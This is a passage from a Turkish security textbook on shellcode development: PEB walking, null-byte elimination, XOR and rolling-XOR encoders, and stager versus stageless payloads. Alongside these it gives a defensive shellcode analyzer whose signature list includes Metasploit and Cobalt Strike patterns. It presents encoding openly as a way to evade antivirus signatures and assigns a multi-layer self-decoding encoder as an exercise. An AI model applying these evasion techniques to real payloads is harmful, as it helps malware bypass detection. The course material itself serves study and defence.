- ntdll'den syscall numarasını çıkar (hook varsa bile — neighbour sorting)
- Bellekte çalıştırılabilir stub oluştur (VirtualAlloc + memcpy + FlushInstructionCache)
- Stub üzerinden NtAllocateVirtualMemory ve NtWriteVirtualMemory çağır
- Çalıştığını doğrula

### Ödev 3: "Process Hollowing Detector" (İleri — Part III Checkpoint)
Bölüm 12'deki ödevden genişletilmiş versiyon:
- Tüm process'lerin bellekteki PE header'ı ile diskteki orijinalini karşılaştır
- Entry point, section sayısı, section isimleri uyuşmazlığı → `[HOLLOW!]`
- PEB.ImageBaseAddress ≠ disk PE header ImageBase → `[REBASE!]`
- ETW ile yeni process'leri real-time kontrol et

---

*Sonraki Bölüm: **Bölüm 26 — Shellcode Geliştirme: Position-Independent Code, Encoder, Stager/Stageless ve Payload Mimarisi***


# BÖLÜM 26: Shellcode Geliştirme — Position-Independent Code, Encoder, Stager ve Payload Mimarisi

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Shellcode, makinenin anadilidir. Derleyicisiz, kütüphanesiz, adressiz çalışır. Onu yazmak, bilgisayarın gerçekte nasıl çalıştığını en derin seviyede anlamaktır."*

---

## 26.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 3 (Assembly), 4 (Stack/Calling Convention), 10 (PE Format), 11 (IAT/EAT — GetProcAddress), 12 (Process/Thread), 14 (Virtual Memory)

- **Position-Independent Code (PIC)** nedir ve neden shellcode bu şekilde yazılır
- x86-64 shellcode'un **yapı taşları**: API resolution, string hashing, null-byte elimination
- **Windows API'yi adressiz çağırma**: PEB → LDR → InMemoryOrderModuleList → kernel32 → GetProcAddress
- **Encoder/Decoder**: XOR, custom cipher, polymorphic shellcode
- **Stager vs Stageless** payload mimarisi
- Shellcode'u **analiz eden** ve **tespit eden** araçlar yazacaksınız

> [!NOTE] **Modern C++ Disiplini**
> Shellcode doğası gereği raw assembly'dir, ancak shellcode'u **yöneten** (yükleyen, analiz eden, test eden) C++ kodu tamamen RAII ve modern standartlarla yazılmıştır.

> [!IMPORTANT] **Etik ve Yasal Uyarı**
> Bu bölüm shellcode'un nasıl çalıştığını anlamanız içindir — amacı: imza tabanlı ve davranışsal tespit araçları geliştirmek. Tüm teknikler kontrollü lab ortamında test edilmelidir.

---

## 26.1 — Shellcode Nedir?

### 🏘️ Köylü Mantığı

Normal bir program dosya olarak diskte yaşar, OS onu yükler, kütüphaneleri bağlar, adresleri çözer. Shellcode ise "bavul gibi" — nereye koyarsan orada çalışması gereken ham makine kodu. Kendi adresini bilmez, kütüphanesi yoktur, her şeyi runtime'da kendisi bulur.

### 🔬 Teknik Derinlik

```
Normal EXE vs Shellcode:

Normal EXE:
  ✓ PE header (OS yükler)
  ✓ Import table (OS API adreslerini çözer)
  ✓ Base address (ImageBase'de yüklenir)
  ✓ .data section (global değişkenler)
  ✓ Entry point (AddressOfEntryPoint)

Shellcode:
  ✗ PE header YOK
  ✗ Import table YOK → API adreslerini KENDİSİ bulmak zorunda
  ✗ Base address YOK → Position-Independent olmalı
  ✗ .data section YOK → String'ler kod içinde inline
  ✗ Entry point = buffer'ın başı (ilk byte'tan çalışır)
  ✗ Null byte (0x00) İÇEREMEZ (strcpy vb. keser)
```

**Shellcode'un çözmesi gereken 3 temel problem:**

1. **API çözümleme:** Hangi fonksiyonları çağıracağım ve adresleri nerede?
2. **Position independence:** Bellekte nereye yüklendiğimi bilmiyorum, adresler nasıl hesaplanır?
3. **Null byte elimination:** Payload string fonksiyonlarıyla taşınıyorsa 0x00 byte'ı olmamalı

---

## 26.2 — PEB Walking: API Adreslerini Bul

### 🔬 Teknik Derinlik

Shellcode'un ilk görevi: `GetProcAddress` ve `LoadLibraryA`'nın adreslerini bulmak. Bunları bulduktan sonra herhangi bir Windows API'yi çağırabilir.

```
PEB Walking Zinciri (x64):

gs:[0x60]                          → PEB (Process Environment Block)
PEB + 0x018                        → PEB_LDR_DATA
PEB_LDR_DATA + 0x020               → InMemoryOrderModuleList (LIST_ENTRY)
                                       │
  İlk giriş → program.exe             │
  İkinci giriş → ntdll.dll            │
  Üçüncü giriş → kernel32.dll    ← BURAYI İSTİYORUZ
                                       │
kernel32.dll base adresi               │
       │                               │
       └→ Export Table → GetProcAddress adresi → HER ŞEYİ çağırabilirsin!
```

### 📌 Mini Örnek: PEB Walker (C++ ile Simülasyon)

```cpp
// peb_api_resolver.cpp
// Derleme: cl /EHsc /W4 /std:c++17 peb_api_resolver.cpp
// Bu kod, shellcode'un yaptığı PEB walking'i C++ ile gösterir.

#include <Windows.h>
#include <winternl.h>  // PEB, LDR yapıları
#include <iostream>
#include <iomanip>
#include <string>
#include <cstdint>
#include <vector>
#include <intrin.h>

#pragma comment(lib, "ntdll.lib")

// DJB2 hash (shellcode'da string karşılaştırma yerine hash kullanılır)
uint32_t Djb2Hash(const char* str) {
    uint32_t hash = 5381;
    while (*str) {
        hash = ((hash << 5) + hash) + static_cast<uint8_t>(*str);
        str++;
    }
    return hash;
}

// Case-insensitive DJB2 (DLL isimleri için)
uint32_t Djb2HashCI(const wchar_t* str) {
    uint32_t hash = 5381;
    while (*str) {
        wchar_t c = (*str >= L'A' && *str <= L'Z') ? (*str + 32) : *str;
        hash = ((hash << 5) + hash) + static_cast<uint8_t>(c);
        str++;
    }
    return hash;
}

// PEB'den modül base adresini bul (hash ile)
void* FindModuleByHash(uint32_t targetHash) {
    // gs:[0x60] → PEB
    auto* peb = reinterpret_cast<PEB*>(__readgsqword(0x60));
    auto* ldr = peb->Ldr;
    
    // InMemoryOrderModuleList'i gez
    auto* head = &ldr->InMemoryOrderModuleList;
    auto* entry = head->Flink;
    
    while (entry != head) {
        auto* mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        
        if (mod->BaseDllName.Buffer) {
            uint32_t hash = Djb2HashCI(mod->BaseDllName.Buffer);
            if (hash == targetHash) {
                return mod->DllBase;
            }
        }
        entry = entry->Flink;
    }
    return nullptr;
}

// Export tablosundan fonksiyon adresi bul (hash ile)
void* FindExportByHash(void* moduleBase, uint32_t targetHash) {
    auto* dos = static_cast<IMAGE_DOS_HEADER*>(moduleBase);
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS*>(
        static_cast<uint8_t*>(moduleBase) + dos->e_lfanew);
    
    auto& exportDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (exportDir.VirtualAddress == 0) return nullptr;
    
    auto* exports = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
        static_cast<uint8_t*>(moduleBase) + exportDir.VirtualAddress);
    
    auto* names    = reinterpret_cast<uint32_t*>(
        static_cast<uint8_t*>(moduleBase) + exports->AddressOfNames);
    auto* ordinals = reinterpret_cast<uint16_t*>(
        static_cast<uint8_t*>(moduleBase) + exports->AddressOfNameOrdinals);
    auto* functions = reinterpret_cast<uint32_t*>(
        static_cast<uint8_t*>(moduleBase) + exports->AddressOfFunctions);
    
    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        auto* name = reinterpret_cast<char*>(
            static_cast<uint8_t*>(moduleBase) + names[i]);
        
        if (Djb2Hash(name) == targetHash) {
            return static_cast<uint8_t*>(moduleBase) + functions[ordinals[i]];
        }
    }
    return nullptr;
}

int main() {
    std::cout << "=== PEB API Resolver (Shellcode Simulasyonu) ===" << std::endl;
    
    // Hedef hash'ler hesapla
    uint32_t kernel32Hash = Djb2HashCI(L"kernel32.dll");
    uint32_t ntdllHash    = Djb2HashCI(L"ntdll.dll");
    
    std::cout << "\n-- DJB2 Hash'ler --" << std::endl;
    std::cout << "  kernel32.dll  : 0x" << std::hex << kernel32Hash << std::endl;
    std::cout << "  ntdll.dll     : 0x" << ntdllHash << std::endl;
    std::cout << "  GetProcAddress: 0x" << Djb2Hash("GetProcAddress") << std::endl;
    std::cout << "  LoadLibraryA  : 0x" << Djb2Hash("LoadLibraryA") << std::endl;
    std::cout << "  VirtualAlloc  : 0x" << Djb2Hash("VirtualAlloc") << std::endl;
    std::cout << "  WinExec       : 0x" << Djb2Hash("WinExec") << std::dec << std::endl;
    
    // PEB walking ile kernel32 bul
    std::cout << "\n-- PEB Walking --" << std::endl;
    void* k32 = FindModuleByHash(kernel32Hash);
    if (k32) {
        std::cout << "  kernel32.dll base: 0x" << std::hex 
                  << reinterpret_cast<uintptr_t>(k32) << std::endl;
        
        // Gerçek GetProcAddress ile doğrula
        auto* expected = reinterpret_cast<void*>(GetModuleHandleA("kernel32.dll"));
        std::cout << "  GetModuleHandle : 0x" 
                  << reinterpret_cast<uintptr_t>(expected) << std::endl;
        std::cout << "  Eslesiyor mu    : " 
                  << (k32 == expected ? "EVET ✓" : "HAYIR ✗") << std::dec << std::endl;
    }
    
    // Export tablosundan API bul
    std::cout << "\n-- Export Table Walking --" << std::endl;
    if (k32) {
        struct ApiTest {
            const char* name;
            uint32_t hash;
        };
        
        std::vector<ApiTest> apis = {
            {"GetProcAddress", Djb2Hash("GetProcAddress")},
            {"LoadLibraryA",   Djb2Hash("LoadLibraryA")},
            {"VirtualAlloc",   Djb2Hash("VirtualAlloc")},
            {"CreateFileA",    Djb2Hash("CreateFileA")},
            {"ExitProcess",    Djb2Hash("ExitProcess")}
        };
        
        for (auto& api : apis) {
            void* addr = FindExportByHash(k32, api.hash);
            void* expected = reinterpret_cast<void*>(
                GetProcAddress(static_cast<HMODULE>(k32), api.name));
            
            std::cout << "  " << std::left << std::setw(20) << api.name;
            if (addr) {
                std::cout << "0x" << std::hex << reinterpret_cast<uintptr_t>(addr);
                std::cout << (addr == expected ? " ✓" : " ✗ (FARKLI!)");
            } else {
                std::cout << "(bulunamadi)";
            }
            std::cout << std::dec << std::endl;
        }
    }
    
    // Shellcode'daki akış
    std::cout << "\n-- Shellcode Akisi --" << std::endl;
    std::cout << R"(
  1. gs:[0x60] → PEB
  2. PEB.Ldr → InMemoryOrderModuleList
  3. 3. entry → kernel32.dll base
  4. PE header → Export Directory
  5. Name table'da hash karsilastirma → GetProcAddress adresi
  6. GetProcAddress("LoadLibraryA") → her DLL'i yukleyebilirsin
  7. Artik Windows API'nin tamami erisilebilir!
)" << std::endl;
    
    return 0;
}
```

---

## 26.3 — Position-Independent Code (PIC) Teknikleri

### 🔬 Teknik Derinlik

```
Shellcode'da Adres Problemi:

Normal kod:
  mov rax, 0x7FF612340000     ; Sabit adres — baska yere yuklenirse CRASH
  call [rax + 0x50]

Shellcode (PIC):
  ; RIP-relative (x64'te doğal):
  lea rax, [rip + offset]     ; Mevcut konuma göre hesapla — HER YERDE çalışır
  
  ; Call-Pop tekniği (klasik x86):
  call next                   ; Stack'e sonraki adres push'lanır
  next:
  pop eax                     ; EAX = mevcut adres → baz olarak kullan
```

**Null Byte Elimination:**

```nasm
; KÖTÜ (null byte içerir):
mov eax, 0x00000055           ; B8 55 00 00 00 → 3 tane 0x00!

; İYİ (null byte yok):
xor eax, eax                  ; 31 C0 → EAX = 0
mov al, 0x55                  ; B0 55 → AL = 0x55, EAX = 0x00000055
; Toplam: 31 C0 B0 55 → sıfır null byte ✓

; String null terminator:
; KÖTÜ: db "calc.exe", 0     ; 0x00 byte!
; İYİ:  XOR ile runtime'da son byte'ı sıfırla
```

---

## 26.4 — Encoder / Decoder

### 🔬 Teknik Derinlik

Encoder, shellcode'u imza tabanlı tespiti atlatmak için dönüştürür. Decoder stub'ı shellcode'un başına eklenir ve çalışma anında orijinali geri yükler.

```
Encoded Shellcode Yapısı:

┌──────────────────────────────────────────────┐
│  Decoder Stub (temiz, bilinen kod)           │
│  ┌─────────────────────────────────────────┐ │
│  │  lea rsi, [rip + encoded_data]          │ │
│  │  mov rcx, encoded_length               │ │
│  │  xor_loop:                              │ │
│  │    xor byte [rsi], KEY                  │ │
│  │    inc rsi                              │ │
│  │    dec rcx                              │ │
│  │    jnz xor_loop                         │ │
│  │  jmp decoded_start                      │ │
│  └─────────────────────────────────────────┘ │
│  encoded_data:                               │
│  [XOR'lanmış shellcode byte'ları]            │
└──────────────────────────────────────────────┘
```

### 📌 Mini Örnek: XOR Encoder/Decoder

```cpp
// shellcode_encoder.cpp
// Derleme: cl /EHsc /W4 /std:c++17 shellcode_encoder.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <vector>
#include <cstdint>
#include <random>
#include <string>
#include <fstream>
#include <algorithm>

// RAII scope guard (VirtualFree için)
class VirtualMemory {
    void* ptr_;
    SIZE_T size_;
public:
    VirtualMemory(SIZE_T size, DWORD protect)
        : ptr_(VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, protect))
        , size_(size) {}
    ~VirtualMemory() { if (ptr_) VirtualFree(ptr_, 0, MEM_RELEASE); }
    VirtualMemory(const VirtualMemory&) = delete;
    VirtualMemory& operator=(const VirtualMemory&) = delete;
    void*  Get()  const { return ptr_; }
    SIZE_T Size() const { return size_; }
    explicit operator bool() const { return ptr_ != nullptr; }
};

// ═══ XOR Encoder ═══
class ShellcodeEncoder {
public:
    struct EncodedPayload {
        std::vector<uint8_t> data;
        uint8_t key;
        size_t  originalSize;
    };
    
    // Tek byte XOR
    static EncodedPayload XorEncode(const std::vector<uint8_t>& shellcode, uint8_t key) {
        EncodedPayload result;
        result.key = key;
        result.originalSize = shellcode.size();
        result.data.resize(shellcode.size());
        
        for (size_t i = 0; i < shellcode.size(); i++) {
            result.data[i] = shellcode[i] ^ key;
        }
        return result;
    }
    
    // Rolling XOR (her byte farklı key)
    static EncodedPayload RollingXorEncode(const std::vector<uint8_t>& shellcode, uint8_t seed) {
        EncodedPayload result;
        result.key = seed;
        result.originalSize = shellcode.size();
        result.data.resize(shellcode.size());
        
        uint8_t key = seed;
        for (size_t i = 0; i < shellcode.size(); i++) {
            result.data[i] = shellcode[i] ^ key;
            key = (key * 31 + 17) & 0xFF;  // PRNG
        }
        return result;
    }
    
    // Decode
    static std::vector<uint8_t> XorDecode(const EncodedPayload& encoded) {
        std::vector<uint8_t> decoded(encoded.originalSize);
        for (size_t i = 0; i < encoded.originalSize; i++) {
            decoded[i] = encoded.data[i] ^ encoded.key;
        }
        return decoded;
    }
    
    // Bad character check (encoder sonrası)
    static bool HasBadChars(const std::vector<uint8_t>& data, 
                             const std::vector<uint8_t>& badChars) {
        for (auto byte : data) {
            if (std::find(badChars.begin(), badChars.end(), byte) != badChars.end())
                return true;
        }
        return false;
    }
    
    // En iyi key'i bul (bad char üretmeyen)
    static uint8_t FindBestKey(const std::vector<uint8_t>& shellcode,
                                const std::vector<uint8_t>& badChars) {
        for (int key = 1; key < 256; key++) {
            auto encoded = XorEncode(shellcode, static_cast<uint8_t>(key));
            if (!HasBadChars(encoded.data, badChars)) {
                return static_cast<uint8_t>(key);
            }
        }
        return 0;  // Bulunamadı
    }
};

// Hex dump
void PrintHex(const std::string& label, const std::vector<uint8_t>& data, size_t maxBytes = 32) {
    std::cout << "  " << label << " (" << data.size() << " byte): ";
    for (size_t i = 0; i < std::min(data.size(), maxBytes); i++) {
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << (int)data[i] << " ";
    }
    if (data.size() > maxBytes) std::cout << "...";
    std::cout << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== Shellcode Encoder/Decoder ===" << std::endl;
    
    // Test shellcode (MessageBoxA çağıran basit stub yerine NOP sled + INT3)
    // Gerçek shellcode yerine güvenli test verisi kullanıyoruz
    std::vector<uint8_t> testShellcode = {
        0x90, 0x90, 0x90, 0x90,  // NOP NOP NOP NOP
        0x48, 0x31, 0xC0,        // xor rax, rax
        0x48, 0x83, 0xC0, 0x42,  // add rax, 0x42
        0xCC,                     // INT3 (breakpoint)
        0xC3                      // RET
    };
    
    PrintHex("Orijinal", testShellcode);
    
    // ── XOR Encode ──
    uint8_t key = 0xAA;
    auto encoded = ShellcodeEncoder::XorEncode(testShellcode, key);
    PrintHex("XOR (key=0xAA)", encoded.data);
    
    // ── Decode ve doğrula ──
    auto decoded = ShellcodeEncoder::XorDecode(encoded);
    PrintHex("Decoded", decoded);
    
    bool match = (decoded == testShellcode);
    std::cout << "  Dogrulama: " << (match ? "BASARILI ✓" : "BASARISIZ ✗") << std::endl;
    
    // ── Rolling XOR ──
    auto rollingEncoded = ShellcodeEncoder::RollingXorEncode(testShellcode, 0x37);
    PrintHex("Rolling XOR", rollingEncoded.data);
    
    // ── Bad character analizi ──
    std::cout << "\n-- Bad Character Analizi --" << std::endl;
    std::vector<uint8_t> badChars = {0x00, 0x0A, 0x0D, 0x20};
    std::cout << "  Bad chars: ";
    for (auto c : badChars) std::cout << "0x" << std::hex << (int)c << " ";
    std::cout << std::dec << std::endl;
    
    uint8_t bestKey = ShellcodeEncoder::FindBestKey(testShellcode, badChars);
    if (bestKey) {
        std::cout << "  En iyi key: 0x" << std::hex << (int)bestKey << std::dec << std::endl;
        auto cleanEncoded = ShellcodeEncoder::XorEncode(testShellcode, bestKey);
        bool hasBad = ShellcodeEncoder::HasBadChars(cleanEncoded.data, badChars);
        std::cout << "  Bad char iceriyor mu: " << (hasBad ? "EVET ✗" : "HAYIR ✓") << std::endl;
    }
    
    // ── C dizisi çıktısı (kopyala-yapıştır için) ──
    std::cout << "\n-- C Array Ciktisi --" << std::endl;
    std::cout << "  unsigned char shellcode[] = {" << std::endl << "    ";
    for (size_t i = 0; i < encoded.data.size(); i++) {
        std::cout << "0x" << std::hex << std::setfill('0') << std::setw(2) 
                  << (int)encoded.data[i];
        if (i < encoded.data.size() - 1) std::cout << ", ";
        if ((i + 1) % 12 == 0) std::cout << std::endl << "    ";
    }
    std::cout << std::dec << std::setfill(' ') << std::endl << "  };" << std::endl;
    
    // İmza tespiti perspektifi
    std::cout << "\n-- EDR/AV Imza Tespiti --" << std::endl;
    std::cout << "  1. Statik imza: bilinen shellcode byte dizisi (ör: fc 48 83 e4 f0)" << std::endl;
    std::cout << "     → XOR encode ile atlatilir" << std::endl;
    std::cout << "  2. Entropy analizi: encoded shellcode YUKSEK entropy" << std::endl;
    std::cout << "     → Normal .text section ~4.5-6.0, encoded ~7.5+" << std::endl;
    std::cout << "  3. Emulasyon: AV shellcode'u sandbox'ta calistirir" << std::endl;
    std::cout << "     → Decode loop sonrasi gercek payload ortaya cikar" << std::endl;
    std::cout << "  4. Heuristik: VirtualAlloc(RWX) + memcpy + call → ALERT" << std::endl;
    
    return 0;
}
```

---

## 26.5 — Stager vs Stageless Payload

### 🔬 Teknik Derinlik

```
Stageless Payload:
┌──────────────────────────────────────────────┐
│  Tek parça shellcode (5-50 KB)               │
│  ┌────────────────────────────────────────┐  │
│  │  API Resolution (PEB walk)             │  │
│  │  Ana işlev (reverse shell, download,   │  │
│  │             file exfil, keylogger...)   │  │
│  │  Tüm fonksiyonellik TEK PARÇADA       │  │
│  └────────────────────────────────────────┘  │
└──────────────────────────────────────────────┘
  ✓ Bağımsız çalışır (ağ gerekmez)
  ✗ Boyut büyük → tespit riski yüksek
  ✗ Esneklik düşük (değiştirmek = yeniden derlemek)

Stager Payload:
┌───────────────────┐    ┌────────────────────────────────┐
│  Stage 0 (300 B)  │───→│  Stage 1 (C2'den indirilir)   │
│  ┌──────────────┐ │    │  ┌───────────────────────────┐│
│  │ API resolve  │ │    │  │ Tam fonksiyonellik:       ││
│  │ Socket open  │ │    │  │ - Reverse shell           ││
│  │ Recv stage1  │ │    │  │ - File manager            ││
│  │ JMP stage1   │ │    │  │ - Keylogger               ││
│  └──────────────┘ │    │  │ - Screenshot              ││
└───────────────────┘    │  └───────────────────────────┘│
                         └────────────────────────────────┘
  ✓ İlk payload çok küçük (AV atlatma kolayı)
  ✓ Esnek (stage 1 değiştirilebilir)
  ✗ Ağ bağlantısı şart (C2 sunucu gerekli)
  ✗ Ağ trafiği tespit edilebilir
```

---

## 26.6 — 🏭 Proje: Shellcode Analyzer

```cpp
// shellcode_analyzer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 shellcode_analyzer.cpp
// Kullanım: shellcode_analyzer.exe <shellcode.bin>

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <iomanip>
#include <cstdint>
#include <cmath>
#include <string>
#include <map>
#include <algorithm>

// Shannon entropy hesapla
double CalculateEntropy(const std::vector<uint8_t>& data) {
    if (data.empty()) return 0.0;
    
    std::map<uint8_t, size_t> freq;
    for (auto b : data) freq[b]++;
    
    double entropy = 0.0;
    double len = static_cast<double>(data.size());
    for (auto& [byte, count] : freq) {
        double p = static_cast<double>(count) / len;
        if (p > 0) entropy -= p * std::log2(p);
    }
    return entropy;
}

// Bilinen shellcode imzalarını ara
struct Signature {
    std::string name;
    std::vector<uint8_t> pattern;
};

std::vector<Signature> GetSignatures() {
    return {
        {"x64 PEB access (gs:[0x60])",       {0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00}},
        {"x64 syscall stub",                  {0x4C, 0x8B, 0xD1, 0xB8}},
        {"Metasploit x64 shikata",            {0xFC, 0x48, 0x83, 0xE4, 0xF0}},
        {"Cobalt Strike x64",                 {0xFC, 0x48, 0x89, 0xCE}},
        {"WinExec call pattern",              {0xFF, 0xD5}},
        {"VirtualAlloc hash (0x91AFCA54)",    {0x54, 0xCA, 0xAF, 0x91}},
        {"XOR decode loop (common)",          {0x80, 0x34}},  // xor byte [rsi+X]
        {"NOP sled",                          {0x90, 0x90, 0x90, 0x90}},
        {"INT3 breakpoint",                   {0xCC}},
    };
}

// Pattern search
bool FindPattern(const std::vector<uint8_t>& data, const std::vector<uint8_t>& pattern, 
                  size_t& foundAt) {
    if (pattern.size() > data.size()) return false;
    
    for (size_t i = 0; i <= data.size() - pattern.size(); i++) {
        bool match = true;
        for (size_t j = 0; j < pattern.size(); j++) {
            if (data[i + j] != pattern[j]) { match = false; break; }
        }
        if (match) { foundAt = i; return true; }
    }
    return false;
}

// Null byte analizi
size_t CountNullBytes(const std::vector<uint8_t>& data) {
    return std::count(data.begin(), data.end(), 0x00);
}

// Basit x86-64 instruction pattern analizi
void AnalyzeInstructions(const std::vector<uint8_t>& data) {
    std::cout << "\n-- Talimat Analizi (ilk 64 byte) --" << std::endl;
    
    size_t limit = std::min(data.size(), size_t(64));
    for (size_t i = 0; i < limit; ) {
        std::cout << "  " << std::hex << std::setfill('0') << std::setw(4) << i << ": ";
        
        uint8_t b = data[i];
        
        // Basit tanıma
        if (b == 0x90) { std::cout << "NOP"; i += 1; }
        else if (b == 0xCC) { std::cout << "INT3"; i += 1; }
        else if (b == 0xC3) { std::cout << "RET"; i += 1; }
        else if (b >= 0x50 && b <= 0x57) { 
            std::cout << "PUSH r" << (b - 0x50); i += 1; 
        }
        else if (b >= 0x58 && b <= 0x5F) { 
            std::cout << "POP r" << (b - 0x58); i += 1; 
        }
        else if (b == 0xE9 && i + 5 <= limit) {
            int32_t offset = *reinterpret_cast<const int32_t*>(&data[i+1]);
            std::cout << "JMP 0x" << std::hex << (i + 5 + offset);
            i += 5;
        }
        else if (b == 0xE8 && i + 5 <= limit) {
            int32_t offset = *reinterpret_cast<const int32_t*>(&data[i+1]);
            std::cout << "CALL 0x" << std::hex << (i + 5 + offset);
            i += 5;
        }
        else {
            std::cout << "DB 0x" << std::setw(2) << (int)b;
            i += 1;
        }
        std::cout << std::dec << std::setfill(' ') << std::endl;
    }
}

int main(int argc, char* argv[]) {
    std::cout << "=== Shellcode Analyzer ===" << std::endl;
    
    std::vector<uint8_t> shellcode;
    
    if (argc > 1) {
        // Dosyadan oku
        std::ifstream file(argv[1], std::ios::binary);
        if (!file) {
            std::cerr << "  Dosya acilamadi: " << argv[1] << std::endl;
            return 1;
        }
        shellcode = std::vector<uint8_t>(
            std::istreambuf_iterator<char>(file),
            std::istreambuf_iterator<char>());
    } else {
        // Demo shellcode
        shellcode = {
            0xFC, 0x48, 0x83, 0xE4, 0xF0, 0x90, 0x90, 0x90,
            0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00,
            0x00, 0x48, 0x8B, 0x40, 0x18, 0x48, 0x8B, 0x40,
            0x20, 0x4C, 0x8B, 0xD1, 0xB8, 0x55, 0x00, 0x00,
            0x00, 0x0F, 0x05, 0xC3, 0xCC, 0x90, 0x90, 0x90
        };
        std::cout << "  (Demo shellcode kullaniliyor — dosya icin: " 
                  << argv[0] << " <dosya>)" << std::endl;
    }
    
    // ── Temel istatistikler ──
    std::cout << "\n-- Temel Istatistikler --" << std::endl;
    std::cout << "  Boyut        : " << shellcode.size() << " byte" << std::endl;
    
    double entropy = CalculateEntropy(shellcode);
    std::cout << "  Entropy      : " << std::fixed << std::setprecision(4) << entropy;
    if (entropy > 7.0)      std::cout << " [YUKSEK — muhtemelen encoded]";
    else if (entropy > 5.0) std::cout << " [ORTA — muhtemelen raw shellcode]";
    else                    std::cout << " [DUSUK — muhtemelen NOP/padding]";
    std::cout << std::endl;
    
    size_t nullCount = CountNullBytes(shellcode);
    std::cout << "  Null byte    : " << nullCount << " (" 
              << std::setprecision(1) << (100.0 * nullCount / shellcode.size()) << "%)" << std::endl;
    if (nullCount == 0) std::cout << "    → Null-free ✓ (string-safe)" << std::endl;
    
    // ── İmza tarama ──
    std::cout << "\n-- Imza Taramasi --" << std::endl;
    auto sigs = GetSignatures();
    int sigCount = 0;
    
    for (auto& sig : sigs) {
        size_t pos = 0;
        if (FindPattern(shellcode, sig.pattern, pos)) {
            std::cout << "  [HIT] " << sig.name << " @ offset 0x" 
                      << std::hex << pos << std::dec << std::endl;
            sigCount++;
        }
    }
    if (sigCount == 0) std::cout << "  Bilinen imza bulunamadi." << std::endl;
    
    // ── Hex dump ──
    std::cout << "\n-- Hex Dump (ilk 64 byte) --" << std::endl;
    size_t dumpLen = std::min(shellcode.size(), size_t(64));
    for (size_t i = 0; i < dumpLen; i += 16) {
        std::cout << "  " << std::hex << std::setfill('0') << std::setw(4) << i << ": ";
        for (size_t j = 0; j < 16 && (i + j) < dumpLen; j++) {
            std::cout << std::setw(2) << (int)shellcode[i + j] << " ";
        }
        std::cout << " ";
        for (size_t j = 0; j < 16 && (i + j) < dumpLen; j++) {
            char c = shellcode[i + j];
            std::cout << (c >= 32 && c < 127 ? c : '.');
        }
        std::cout << std::dec << std::setfill(' ') << std::endl;
    }
    
    // ── Instruction analizi ──
    AnalyzeInstructions(shellcode);
    
    // ── Risk değerlendirmesi ──
    std::cout << "\n-- Risk Degerlendirmesi --" << std::endl;
    int risk = 0;
    if (entropy > 7.0) { risk += 2; std::cout << "  [+2] Yuksek entropy (obfuscation)" << std::endl; }
    if (nullCount == 0) { risk += 1; std::cout << "  [+1] Null-free (shellcode optimize)" << std::endl; }
    if (sigCount > 0)   { risk += 3; std::cout << "  [+3] Bilinen shellcode imzasi" << std::endl; }
    if (shellcode.size() < 1024) { risk += 1; std::cout << "  [+1] Kucuk boyut (< 1KB)" << std::endl; }
    
    std::cout << "  Toplam risk skoru: " << risk << "/7" << std::endl;
    if (risk >= 5)      std::cout << "  Karar: [CRITICAL] Yuksek olasilikla shellcode" << std::endl;
    else if (risk >= 3) std::cout << "  Karar: [WARNING] Supheli — ileri analiz gerekli" << std::endl;
    else                std::cout << "  Karar: [INFO] Dusuk risk" << std::endl;
    
    return 0;
}
```

---

## 26.7 — Bölüm Özeti

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `peb_api_resolver.cpp` | PEB walk → kernel32 → export hash matching | Analiz — API resolution mekanizmasını anlama |
| `shellcode_encoder.cpp` | XOR, rolling XOR, bad char elimination | Araç — encode/decode + C array çıktısı |
| `shellcode_analyzer.cpp` | Entropy, imza tarama, hex dump, risk skorlama | Savunma — shellcode tespiti ve analizi |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Multi-Layer Encoder" (Orta)
Shellcode'u birden fazla katmanda encode eden araç:
- Katman 1: XOR (tek byte key)  
- Katman 2: Byte rotation (her byte'ı N pozisyon kaydır)
- Katman 3: Byte order shuffle (index tablosuyla)
- Her katman için decoder stub üret
- Çıktı: tek parça self-decoding shellcode

### Ödev 2: "YARA Rule Generator" (İleri)
`shellcode_analyzer` çıktısını kullanarak otomatik YARA kuralı üreten araç:
- Sabit byte dizilerinden string kuralı oluştur
- Entropy kontrolü ekle (`math.entropy`)
- Dosya boyutu sınırı ekle
- Çıktı: `.yar` dosyası, doğrudan YARA ile kullanılabilir

### Ödev 3: "Shellcode Emulator" (İleri — Mini-EDR Entegrasyonu)
Basit x86-64 emülatör:
- Register state (RAX-R15, RSP, RIP, RFLAGS)
- NOP, MOV, XOR, ADD, SUB, PUSH, POP, CALL, RET, JMP, Jcc
- Bellek: 4KB sanal stack + 4KB data
- Step-by-step çalıştırma + register dump
- XOR decode loop'unu emüle et → decoded payload'ı çıkart

---

*Sonraki Bölüm: **Bölüm 27 — Rootkit Kavramları: IAT Manipulation, DKOM, Bootkits ve Driver-Level Evasion***


# BÖLÜM 27: Rootkit Kavramları — IAT Manipulation, DKOM, Bootkits ve Driver-Level Evasion

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Rootkit, sistemin gözlerini kör eden yazılımdır. Process listesinden kaybolursun, dosya sisteminden silinirsin, ağ trafiğinde görünmezsin — ama oradasındır."*

---

## 27.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 10 (PE Format), 11 (IAT/EAT), 12 (EPROCESS), 13 (NTAPI), 14 (Virtual Memory), 15 (Kernel Driver), 24 (EDR Mimarisi)

- **User-mode rootkit** teknikleri: API hooking ile bilgi gizleme
- **Kernel-mode rootkit** teknikleri: DKOM (Direct Kernel Object Manipulation)
- **Bootkit** kavramı: OS yüklenmeden önce kontrolü ele geçirme
- **UEFI rootkit** ve Secure Boot'un rolü
